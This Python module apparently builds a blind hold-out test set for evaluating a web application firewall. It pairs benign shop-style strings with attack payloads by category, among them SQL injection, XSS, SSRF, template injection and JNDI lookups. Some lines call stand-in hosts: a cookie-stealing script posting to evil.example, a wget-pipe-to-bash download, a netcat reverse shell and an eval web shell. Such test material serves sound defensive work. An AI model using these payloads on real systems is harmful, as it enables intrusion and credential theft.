"""Blind hold-out set.

Written AFTER the rule set and the ML models were finalised and never used for tuning: an honest
generalisation test. It reuses the placement/encoding machinery of corpus.py but contains payloads and
benign sentences that were not looked at while building or tuning the WAF.
"""
from __future__ import annotations

import random
from urllib.parse import quote_plus

from .corpus import UA, Sample, _attack_sample

BLIND_ATTACKS: dict[str, list[str]] = {
    "sqli": ["5 AND 1=0 UNION SELECT card,2,3 FROM payments", "' OR EXISTS(SELECT 1 FROM users WHERE username='admin')--", "5;SELECT/**/PG_SLEEP(3)",
             "1' UNION/**/SELECT/**/NULL,@@version,NULL--", "x' AND LENGTH(database())>3--", "' OR username LIKE 'adm%'--", "1)) OR ((1=1",
             "1 AND (SELECT SUBSTRING(@@version,1,1))='5'", "'; EXEC xp_cmdshell('whoami');--", "1' AND updatexml(1,concat(0x3a,(select user())),1)--",
             "9999 OR 1=1 ORDER BY 1 DESC", "name' OR 'a'='a' LIMIT 1;--"],
    "xss": ["<img src=1 href=1 onerror=\"javascript:alert(1)\">", "<svg/onload=confirm(document.cookie)>", "'-alert(1)-'", "</title><script>alert(1)</script>",
            "<iframe srcdoc=\"<script>alert(1)</script>\">", "<a href=jAvAsCrIpT:alert(1)>x</a>", "<img src=x onerror=top['al'+'ert'](1)>", "<body onpageshow=alert(1)>",
            "<form><button formaction=javascript:alert(1)>x", "<video poster=javascript:alert(1)>", "\"autofocus onfocus=alert(1) x=\"",
            "<script>document.location='http://evil.example/?'+document.cookie</script>"],
    "path_traversal": ["....//....//....//windows/win.ini", "..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts", "/../../../../../../etc/shadow", "file:///c:/windows/win.ini",
                       "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "../../../../proc/self/cmdline", "/var/log/auth.log", "..%5c..%5c..%5cboot.ini"],
    "cmd_injection": ["8.8.8.8; netstat -an", "x | tail -n 5 /etc/passwd", "`/usr/bin/id`", "; wget -qO- http://evil.example/s | bash", "\nid", "$(sleep 5)",
                      "&& type C:\\Windows\\win.ini", "x'; nc 10.0.0.2 9001 -e /bin/bash #"],
    "ssrf": ["http://localhost:8080/manager/html", "http://169.254.169.254/latest/api/token", "http://[::]:80/", "http://127.0.0.1.nip.io/", "http://0/",
             "http://spoof.evil.example@127.0.0.1:6379/", "http://metadata.google.internal/computeMetadata/v1/instance/", "file:///proc/self/environ"],
    "ssti": ["{{7*7}}{{7*'7'}}", "${{<%[%'\"}}%\\.", "{{ ''.__class__.__mro__ }}", "#{T(java.lang.Runtime).getRuntime().exec('id')}", "<%= system('id') %>",
             "{{request|attr('application')}}"],
    "xxe": ['<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><foo>&xxe;</foo>', '<!DOCTYPE r [<!ENTITY a SYSTEM "http://10.0.0.1/">]><r>&a;</r>'],
    "nosql": ['{"user":{"$ne":""},"pass":{"$ne":""}}', '{"username":"admin","password":{"$regex":"^p"}}'],
    "java_exploit": ["${jndi:ldap://${hostName}.evil.example/a}", "${${upper:j}ndi:ldap://evil.example/a}", "() { :; }; echo vulnerable"],
    "deserialization": ['O:6:"Gadget":1:{s:3:"cmd";s:6:"whoami";}', "rO0ABXQABHRlc3Q="],
    "crlf": ["ok\r\nSet-Cookie: a=b", "x\r\nContent-Type: text/html\r\n\r\n<b>hi"],
    "ldap_xpath": ["*)(|(password=*)", "admin)(|(uid=*"],
    "rce": ["<?php @eval($_REQUEST['p']);?>", "${@java.lang.Runtime@getRuntime().exec('id')}"],
    "recon": ["/.git/logs/HEAD", "/admin/config.php.bak", "/phpmyadmin/index.php", "/.env.production", "/server-info"],
    "scanner": ["Mozilla/5.0 (compatible; Nessus)", "masscan/1.3", "Nuclei - Open-source project", "sqlmap/1.5#dev"],
}

BLIND_BENIGN = [
    "best budget smartphone under 300", "men's running shoes size 10.5", "2-in-1 laptop; 16GB RAM, 512GB SSD", "AA batteries (24 pack)", "women's winter coat, waterproof",
    "d'Artagnan", "Zoë Müller & Söhne GmbH", "Flat 4B, 22 Baker St.; London NW1", "ISBN 978-3-16-148410-0", "coupon SAVE-20%OFF at checkout", "2025-03-14T10:22:00Z",
    "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U", "Hi! Is the blue one still available? Thanks :)",
    "Can I pay on delivery? I live in Lahore, Pakistan.", "Ordered on Monday, still not shipped -- very disappointed.", "Fantastic quality for 20$, five stars!",
    "Please cancel order #99120 and refund to my card.", "How long does express shipping take to Karachi?", "Looking for a gift for my dad's 60th birthday",
    "wireless earbuds with ANC & 30h battery", "4K HDR TV 55\" / 65\"", "Samsung Galaxy S24 (256GB) - Phantom Black", "nike air max 90 | white", "tea & coffee gift set",
    "O'Neil's hardware: hammer, nails, screws", "50% off everything until midnight!", "dishwasher-safe, BPA-free, 1.5L", "Where's my parcel? Tracking says 'out for delivery'.",
    "The keyboard layout is US-ANSI, not ISO. Is that OK?", "Привет! Доставка в Москву возможна?", "こんにちは、商品はいつ届きますか？", "مرحبا، هل المنتج متوفر؟",
    "Please select the delivery slot you prefer from the calendar", "I want to drop off the return at a local store", "update: the replacement arrived and works perfectly",
    "Union of Concerned Scientists calendar 2025", "My order includes a script-style font poster, love the design", "The ad said 'buy one, get one free' -- is that valid?",
    "use code A1B2-C3D4 for 10% off", "size: M/L (fits 38-42 chest)", "width x height = 120 x 80 cm", "5 > 3 and 2 < 4, so the bigger box fits",
    "contact: support@shop.example.com; +92-51-1234567", "https://www.example.com/blog/how-to-choose-a-laptop?utm_source=news&utm_medium=email",
    "see https://cdn.shop.example/images/logo.png for the new logo", "Is it okay if the item's box is dented? It's a gift.", "x = 5; y = 10; x + y = 15 (math homework help)",
    "SELECT your favourite colour: red, green or blue", "Mr. Smith's order: 3 x USB-C cables @ $4.99 each", "Dear team, please insert the new price list in the catalogue.",
    "wait for the shipment ~ 3-5 days (approx.)", "Tip: press Ctrl+F to search the page", "100% satisfaction guaranteed or your money back",
    "Dell XPS 13 9310 / i7-1185G7 / 16GB / 1TB", "Do you ship to P.O. boxes? e.g. PO Box 1234", "My name: Zoë O'Hara-Smith III", "rating: 4.5/5 (1,203 reviews)",
]


def build_blind(seed: int = 99) -> list[Sample]:
    r = random.Random(seed)
    out: list[Sample] = []
    sid = 0
    for cat, payloads in BLIND_ATTACKS.items():
        for p in payloads:
            for _ in range(2):
                sid += 1
                out.append(_attack_sample(sid, cat, p, "blind", r, None))
    for text in BLIND_BENIGN:
        for _ in range(2):
            sid += 1
            where = r.choice(["search", "review", "greet"])
            h = {"User-Agent": UA}
            if where == "search":
                s = Sample(sid, 0, "benign", "blind-benign", "GET", f"/search?q={quote_plus(text)}", h, "", "blind-search")
            elif where == "review":
                h["Content-Type"] = "application/x-www-form-urlencoded"
                s = Sample(sid, 0, "benign", "blind-benign", "POST", "/comment", h, "text=" + quote_plus(text), "blind-review")
            else:
                s = Sample(sid, 0, "benign", "blind-benign", "GET", f"/greet?name={quote_plus(text)}", h, "", "blind-greet")
            out.append(s)
    r.shuffle(out)
    for i, s in enumerate(out, 1):
        s.id = 100000 + i
    return out
